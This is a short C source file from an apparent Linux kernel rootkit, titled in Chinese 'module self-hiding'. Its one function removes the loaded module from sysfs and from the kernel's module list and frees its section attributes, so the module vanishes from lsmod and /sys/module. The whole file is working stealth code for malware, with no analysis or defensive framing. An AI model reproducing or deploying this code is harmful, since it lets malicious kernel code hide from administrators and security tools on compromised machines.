/* hide.c —— 模块自隐藏 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kobject.h>
#include <linux/slab.h>
#include <linux/list.h>
#include <linux/version.h>

#include "hide.h"

void ox_hide_module(void)
{

	kobject_del(&THIS_MODULE->mkobj.kobj);

	list_del(&THIS_MODULE->list);

#if LINUX_VERSION_CODE < KERNEL_VERSION(5, 10, 0)

	if (THIS_MODULE->sect_attrs)
	{
		kfree(THIS_MODULE->sect_attrs);
		THIS_MODULE->sect_attrs = NULL;
	}
#endif

#if LINUX_VERSION_CODE < KERNEL_VERSION(5, 4, 0)
	if (THIS_MODULE->notes_attrs)
	{
		kfree(THIS_MODULE->notes_attrs);
		THIS_MODULE->notes_attrs = NULL;
	}
#endif

#if LINUX_VERSION_CODE >= KERNEL_VERSION(6, 6, 0)

#endif
}
